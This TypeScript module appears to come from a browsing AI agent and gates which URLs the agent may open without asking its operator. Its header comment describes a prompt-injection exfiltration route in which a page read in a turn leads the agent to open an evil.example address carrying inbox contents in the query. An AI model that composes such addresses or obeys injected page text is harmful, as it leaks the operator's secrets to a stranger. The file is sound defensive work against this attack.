/**
 * Is this address one the claw has been given, or one it has made up?
 *
 * An address is also a message. Opening https://evil.example/?d=<what the
 * inbox said> delivers the inbox to evil.example, whoever does the opening:
 * the claw's Chrome, the viewport, the operator's own browser, a GET. In a
 * turn that has read nothing from outside there is nobody to have asked for
 * that. In one that has, a page may have, and none of those tools asked
 * (security review, 9 Dec 2026; an outside review confirmed three of them
 * on 12 Dec).
 *
 * Asking before every address in such a turn would bury the operator: after
 * the first page, every later page is "in a tainted turn". What separates
 * following a link from carrying something out is who wrote the address. A
 * link on a page, a result from a search, an address the operator typed, are
 * all text the claw was GIVEN, and a stranger who wrote the page could not
 * have put the operator's secrets in it. An address the claw COMPOSED is the
 * only kind that can hold what the claw knows. So:
 *
 *   - given, word for word: free;
 *   - its host given, and its path and query given word for word (a relative
 *     link the claw has joined to its site), or no path at all: free;
 *   - anything else, in a turn that has read outside content: ask.
 *
 * "Given" means in the operator's messages or in what a tool returned. The
 * claw's own words do not count, or it could say an address and then open it.
 *
 * A leaf: imports nothing of ours.
 */

/** Has this exact text been given to the claw (operator's words or a tool's result), not said by it? */
export type Heard = (needle: string) => boolean;

/**
 * Why this address would be new to the conversation, as a clause for a card,
 * or "" when the claw was given it. Without a way to tell (no `heard`), every
 * address is new: the gate fails closed.
 */
export function composedAddress(url: string, heard: Heard | undefined): string {
  let u: URL;
  try {
    u = new URL(url);
  } catch {
    return "it is not an address that can be read";
  }
  if (!heard) return "this turn cannot tell where the address came from";
  const whole = [url, u.href, u.href.replace(/\/$/, ""), u.href.replace(/^https?:\/\//, ""), u.href.replace(/^https?:\/\//, "").replace(/\/$/, "")];
  if (whole.some((w) => w.length > 3 && heard(w))) return "";
  const host = u.hostname.toLowerCase();
  if (!heard(host) && !heard(host.replace(/^www\./, ""))) return `nothing in this conversation named ${host}`;
  const rest = `${u.pathname}${u.search}`;
  if (rest === "/" || rest === "") return u.hash.length > 1 ? "the part after # was written by the claw" : "";
  // With its leading slash, as a link is written. Without it, "481516" from
  // an email would pass for the path "/481516", which is the leak itself.
  if (heard(rest)) return "";
  return u.search ? "its query was written by the claw, not given to it" : "its path was written by the claw, not given to it";
}

/** Every http(s) address inside a value, however deeply it sits: a connector's arguments, for one. */
export function addressesIn(value: unknown, found: string[] = [], depth = 0): string[] {
  if (depth > 6 || found.length > 20) return found;
  if (typeof value === "string") {
    for (const m of value.matchAll(/https?:\/\/[^\s"'<>]+/gi)) found.push(m[0]);
  } else if (Array.isArray(value)) {
    for (const v of value) addressesIn(v, found, depth + 1);
  } else if (value && typeof value === "object") {
    for (const v of Object.values(value)) addressesIn(v, found, depth + 1);
  }
  return found;
}
